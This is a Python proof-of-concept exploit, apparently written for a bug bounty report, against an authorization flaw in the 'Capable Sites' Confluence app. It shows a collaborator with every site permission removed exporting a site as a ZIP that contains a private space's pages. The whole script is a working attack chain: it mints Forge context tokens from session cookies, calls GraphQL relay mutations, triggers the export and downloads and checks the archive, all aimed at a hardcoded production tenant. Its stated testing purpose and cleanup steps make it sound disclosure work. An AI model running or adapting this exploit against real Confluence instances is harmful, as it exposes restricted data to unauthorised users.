#!/usr/bin/env python3
"""Capable Sites ZIP export access-control PoC (controlled test accounts only).

Reproduces: a site collaborator whose 11 site permissions are all false (and who
cannot read a private Confluence space through REST or the app's preview paths)
can export the site as a ZIP and receive the private space's pages.

Run with Python 3 only. Supply session cookies in the environment:
  CAPABLE_COOKIE_A   session cookie for the Confluence admin/site-owner account
  CAPABLE_COOKIE_B   session cookie for the low-privilege site-collaborator account
Optional overrides: CAPABLE_SITE_ID, CAPABLE_PRIVATE_SPACE_KEY,
CAPABLE_PRIVATE_SPACE_ID, CAPABLE_FIXTURE_PAGE_ID, CAPABLE_FIXTURE_CANARY.

The script creates two temporary canary pages as account A, demonstrates the
boundary, performs the export as B, verifies the canaries in the ZIP, and
restores the site and permissions and deletes the temporary pages.
"""

import hashlib
import io
import json
import os
import sys
import time
import urllib.error
import urllib.request
import zipfile

HOST = "gogle0points.atlassian.net"
BASE = "https://" + HOST
SITE_ID = os.environ.get("CAPABLE_SITE_ID", "d2169937-5350-48a9-9299-7a23cab43ee4")
PRIVATE_SPACE_KEY = os.environ.get("CAPABLE_PRIVATE_SPACE_KEY", "BHREST214432")
PRIVATE_SPACE_ID = os.environ.get("CAPABLE_PRIVATE_SPACE_ID", "3440645")
FIXTURE_PAGE_ID = os.environ.get("CAPABLE_FIXTURE_PAGE_ID", "3440702")
FIXTURE_CANARY = os.environ.get("CAPABLE_FIXTURE_CANARY", "BH_PRIVATE_CANARY_7c41d9")

CLOUD = "9476e477-625b-48ff-97cb-8ab376cb4575"
WORKSPACE = "725b1575-72db-4d46-bc69-1fc64dcc4b05"
INSTALL = "b4cdb844-dc4a-4dcd-89b3-f812cc1ec527"
CTX_IDS = ["ari:cloud:confluence:%s:workspace/%s" % (CLOUD, WORKSPACE)]
EXT_ID = ("ari:cloud:ecosystem::extension/"
          "940ba09e-2961-4460-b5d2-92bc1d4754e8/"
          "a4748ec2-e494-4e79-8df6-4bef5e1e06a3/static/conf-wrapper-space")
ENVID = "a4748ec2-e494-4e79-8df6-4bef5e1e06a3"
LOCAL_ID = ("ari-cloud-ecosystem--extension-"
            "940ba09e-2961-4460-b5d2-92bc1d4754e8-"
            "a4748ec2-e494-4e79-8df6-4bef5e1e06a3-static-conf-wrapper-space")
APPVER = "14.9.0"
B_ACCOUNT = "712020:4a2ffddb-c6af-4bbb-ac6f-95f91d5bddea"
MINT_PATH = ("/gateway/api/graphql/pq/"
             "aebc4ac6f19efb4f09e20cf9c09e3afa223b9374353fd6d698d7b653144dd21f"
             "?operation=useGetContextTokenMutation")
RELAY_PATH = ("/gateway/api/graphql/pq/"
              "17357ad13472c97d7073c2a1eb4b600d98011b17893ba0a316e9e5de283bfc82"
              "?operation=useInvokeExtensionRelayMutation")
PERMS = ["edit", "publish", "access", "accessMode", "integrations", "customCss",
         "spaces", "publishingMode", "domains", "askAi", "takeOffline"]
ALL_FALSE = {k: False for k in PERMS}
BASELINE = dict(ALL_FALSE, edit=True, publish=True)
LAST = [0.0]


def gate():
    wait = 1.05 - (time.time() - LAST[0])
    if wait > 0:
        time.sleep(wait)
    LAST[0] = time.time()


def cookies():
    return {"a": os.environ.get("CAPABLE_COOKIE_A", ""),
            "b": os.environ.get("CAPABLE_COOKIE_B", "")}


def post_json(who, path, body):
    gate()
    req = urllib.request.Request(
        BASE + path, data=json.dumps(body).encode(), method="POST",
        headers={"Cookie": cookies()[who], "Content-Type": "application/json",
                 "Origin": BASE, "Referer": BASE + "/",
                 "X-Requested-With": "XMLHttpRequest",
                 "User-Agent": "Mozilla/5.0 capable-sites-poc"})
    try:
        r = urllib.request.urlopen(req, timeout=45)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def rest(who, method, path, body=None):
    gate()
    data = None
    headers = {"Cookie": cookies()[who], "Accept": "application/json",
               "Origin": BASE, "Referer": BASE + "/",
               "User-Agent": "Mozilla/5.0 capable-sites-poc"}
    if body is not None:
        data = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    try:
        r = urllib.request.urlopen(req, timeout=45)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def context(who):
    sp = {"id": "1277954", "key": "BHTEST"}
    return {"localId": LOCAL_ID, "environmentId": ENVID,
            "environmentType": "PRODUCTION", "moduleKey": "conf-wrapper-space",
            "siteUrl": BASE, "appVersion": APPVER,
            "extension": {"space": sp, "type": "confluence:spacePage"},
            "spaceKey": sp["key"], "space": sp,
            "type": "confluence:spacePage", "macro": None}


def mint(who):
    body = {"operationName": "useGetContextTokenMutation",
            "variables": {"cloudId": CLOUD,
                          "input": {"contextIds": CTX_IDS,
                                    "extensionSpecificContexts": {
                                        "appVersion": APPVER, "context": context(who),
                                        "extensionId": EXT_ID,
                                        "extensionType": "confluence:spacePage",
                                        "installationId": INSTALL}}}}
    _st, raw = post_json(who, MINT_PATH, body)
    try:
        j = json.loads(raw)
    except ValueError:
        raise RuntimeError("could not mint Forge context token")
    tok = (((j.get("data") or {}).get("confluence_generateForgeContextToken") or {})
           .get("forgeContextToken") or {}).get("jwt")
    if not tok:
        raise RuntimeError("context-token mint returned no jwt")
    return tok


def rpc(who, path, inp, typ="query"):
    tok = mint(who)
    call = {"functionKey": "rpc", "payload": {"type": typ, "path": path,
                                              "input": inp, "isBatchCall": False}}
    body = {"operationName": "useInvokeExtensionRelayMutation",
            "variables": {"input": {"contextIds": CTX_IDS, "extensionId": EXT_ID,
                                    "payload": {"call": call, "context": context(who),
                                                "contextToken": tok},
                                    "entryPoint": "resolver"}}}
    st, raw = post_json(who, RELAY_PATH, body)
    try:
        j = json.loads(raw)
    except ValueError:
        return st, {"error": {"message": "non-JSON relay response"}}
    ie = ((j.get("data") or {}).get("invokeExtension") or {})
    resp = ie.get("response") or {}
    inner = resp.get("body") if isinstance(resp, dict) else resp
    if inner is None:
        return st, ie.get("errors") or {"error": {"message": "empty relay response"}}
    return st, inner


def error_message(inner):
    if not isinstance(inner, dict):
        return str(inner)[:160]
    e = inner.get("error")
    if isinstance(e, dict):
        data = e.get("data") if isinstance(e.get("data"), dict) else {}
        return "%s %s" % (data.get("code") or e.get("code"), e.get("message") or "")


def main():
    if not os.environ.get("CAPABLE_COOKIE_A") or not os.environ.get("CAPABLE_COOKIE_B"):
        print("Set CAPABLE_COOKIE_A and CAPABLE_COOKIE_B to authorized test-account session cookies.")
        return 2
    print("Capable Sites export authorization PoC — controlled test accounts only")
    print("Asset: https://%s  |  Site: %s  |  Private space: %s (%s)" %
          (HOST, SITE_ID, PRIVATE_SPACE_KEY, PRIVATE_SPACE_ID))
    print("=" * 78)
    extras = []
    space_added = False
    perms_changed = False
    suffix = time.strftime("%H%M%S", time.gmtime())
    try:
        print("STEP 1 — create two temporary controlled canary pages in the private space as A")
        for n in ("2", "3"):
            title = "BH Video Restricted Record %s %s" % (n, suffix)
            canary = "BH_VIDEO_CANARY_R%s_%s" % (n, suffix)
            st, txt = rest("a", "POST", "/wiki/rest/api/content", {
                "type": "page", "title": title,
                "space": {"key": PRIVATE_SPACE_KEY},
                "body": {"storage": {"value": "<p>%s</p>" % canary,
                                     "representation": "storage"}}})
            if st != 200:
                print("  failed to create canary page: HTTP %s" % st)
                return 1
            pid = json.loads(txt)["id"]
            extras.append({"id": pid, "canary": canary, "title": title})
            print("  created page id=%s canary=%s" % (pid, canary))

        print("\nSTEP 2 — remove all 11 site permissions from collaborator B")
        st, inner = rpc("a", "sites.confluence.site.setCollaborators", {
            "siteId": SITE_ID, "userIds": [B_ACCOUNT], "groupIds": [],
            "permissions": ALL_FALSE}, "mutation")
        if not (isinstance(inner, dict) and (inner.get("result") or {}).get("data")):
            print("  setCollaborators failed:", error_message(inner))
            return 1
        perms_changed = True
        st, inner = rpc("a", "sites.confluence.site.getCollaborators", {"siteId": SITE_ID})
        perms = ((inner.get("result") or {}).get("data") or {}).get("permissions") or {}
        print("  getCollaborators permissions:", json.dumps(perms))
        if any(perms.get(k) for k in PERMS):
            print("  error: expected all permissions false")
            return 1

        print("\nSTEP 3 — admin A adds the private space to the site scope (not promoted)")
        st, inner = rpc("a", "sites.confluence.site.update", {
            "siteId": SITE_ID, "spaceKeys": ["BHTEST", PRIVATE_SPACE_KEY]}, "mutation")
        if not (inner.get("result") or {}).get("data"):
            print("  site.update failed:", error_message(inner))
            return 1
        space_added = True
        st, inner = rpc("a", "sites.confluence.site.getFull", {"siteId": SITE_ID})
        keys = ((inner.get("result") or {}).get("data") or {}).get("spaceKeys")
        print("  site.getFull (A) spaceKeys:", keys)

        print("\nSTEP 4 — controls as B: REST / preview / publish-permission boundary")
        st, txt = rest("b", "GET", "/wiki/rest/api/content/%s?expand=body.storage" % FIXTURE_PAGE_ID)
        print("  B REST GET private page %s -> HTTP %s (%s)" %
              (FIXTURE_PAGE_ID, st, "Space is restricted" if "Space is restricted" in txt else "unexpected"))
        st, inner = rpc("b", "sites.confluence.site.previewPage", {
            "siteId": SITE_ID, "pageId": FIXTURE_PAGE_ID})
        print("  B previewPage private page ->", error_message(inner))
        st, inner = rpc("b", "sites.confluence.site.previewSite", {
            "siteId": SITE_ID, "view": "homepage"})
        b_html = json.dumps(inner)
        print("  B previewSite homepage includes %s: %s" %
              (PRIVATE_SPACE_KEY, PRIVATE_SPACE_KEY in b_html))
        st, inner = rpc("a", "sites.confluence.site.previewSite", {
            "siteId": SITE_ID, "view": "homepage"})
        a_html = json.dumps(inner)
        print("  A previewSite homepage includes %s: %s" %
              (PRIVATE_SPACE_KEY, PRIVATE_SPACE_KEY in a_html))
        st, inner = rpc("b", "sites.confluence.site.deploy", {
            "siteId": SITE_ID, "mode": "deploy"}, "mutation")
        print("  B deploy(mode=deploy) ->", error_message(inner))
        st, inner = rpc("b", "sites.confluence.site.promote", {"siteId": SITE_ID}, "mutation")
        print("  B promote ->", error_message(inner))

        print("\nSTEP 5 — exploit as B: ZIP export despite zero site permissions")
        st, inner = rpc("b", "sites.confluence.site.deploy", {
            "siteId": SITE_ID, "mode": "zip"}, "mutation")
        data = (inner.get("result") or {}).get("data") or {}
        proc = data.get("processId")
        print("  deploy(mode=zip) success=%s processId=%s" % (data.get("success"), proc))
        if not proc:
            print("  export did not start:", error_message(inner))
            return 1
        final = None
        for _ in range(30):
            st, inner = rpc("b", "sites.confluence.site.deployProgress", {
                "siteId": SITE_ID, "processId": proc})
            d = (inner.get("result") or {}).get("data") or {}
            if d.get("status") in ("success", "failed", "aborted"):
                final = d
                break
            time.sleep(1.0)
        if not final or final.get("status") != "success":
            print("  export did not succeed:", json.dumps(final or {}))
            return 1
        print("  deployProgress: status=%s totalPages=%s completedSpaces=%s totalSpaces=%s" %
              (final.get("status"), final.get("totalPages"),
               final.get("completedSpaces"), final.get("totalSpaces")))
        st, inner = rpc("b", "sites.confluence.site.buildZipDownloadUrl", {
            "siteId": SITE_ID, "processId": proc}, "mutation")
        url = ((inner.get("result") or {}).get("data") or {}).get("downloadUrl")
        if not url:
            print("  buildZipDownloadUrl failed:", error_message(inner))
            return 1
        gate()
        req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0 capable-sites-poc"})
        with urllib.request.urlopen(req, timeout=60) as r:
            blob = r.read()
        digest = hashlib.sha256(blob).hexdigest()
        z = zipfile.ZipFile(io.BytesIO(blob))
        names = z.namelist()
        canaries = [FIXTURE_CANARY] + [e["canary"] for e in extras]
        counts = {}
        files = {}
        for c in canaries:
            hits = []
            total = 0
            for n in names:
                try:
                    text = z.read(n).decode("utf-8", "replace")
                except Exception:
                    text = ""
                k = text.count(c)
                if k:
                    total += k
                    hits.append(n)
            counts[c] = total
            files[c] = hits
        print("  archive: %s bytes, %s entries, sha256=%s" % (len(blob), len(names), digest))
        print("  canary counts in archive:", json.dumps(counts))
        print("  files containing canaries:", json.dumps(files))
        print("  private-space files in archive:", json.dumps(
            sorted(n for n in names if PRIVATE_SPACE_KEY.lower() in n.lower())))
        if all(counts.get(c, 0) > 0 for c in canaries):
            print("  PROOF: zero-permission collaborator B downloaded the site export containing")
            print("         %s private-space canary page(s) from %s." % (len(canaries), PRIVATE_SPACE_KEY))
        else:
            print("  PROOF FAILED: expected canaries were not all present in the archive")
            return 1
        print("=" * 78)
    finally:
        print("\nSTEP 6 — restore state")
        if space_added:
            st, inner = rpc("a", "sites.confluence.site.update", {
                "siteId": SITE_ID, "spaceKeys": ["BHTEST"]}, "mutation")
            print("  restore site spaceKeys=['BHTEST']:", json.dumps((inner.get("result") or {}).get("data")))
        if perms_changed:
            st, inner = rpc("a", "sites.confluence.site.setCollaborators", {
                "siteId": SITE_ID, "userIds": [B_ACCOUNT], "groupIds": [],
                "permissions": BASELINE}, "mutation")
            print("  restore B collaborator permissions (edit+publish):",
                  json.dumps(((inner.get("result") or {}).get("data") or {}).get("success")))
        for e in extras:
            st, _ = rest("a", "DELETE", "/wiki/rest/api/content/%s" % e["id"])
            print("  delete temporary canary page id=%s -> HTTP %s" % (e["id"], st))
        st, txt = rest("a", "GET", "/wiki/rest/api/content?spaceKey=%s&limit=50&type=page" % PRIVATE_SPACE_KEY)
        try:
            left = [r["id"] for r in (json.loads(txt).get("results") or [])]
        except Exception:
            left = []
        print("  private-space page ids after cleanup:", left)
        st, inner = rpc("a", "sites.confluence.site.getFull", {"siteId": SITE_ID})
        print("  final site.getFull spaceKeys:",
              ((inner.get("result") or {}).get("data") or {}).get("spaceKeys"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
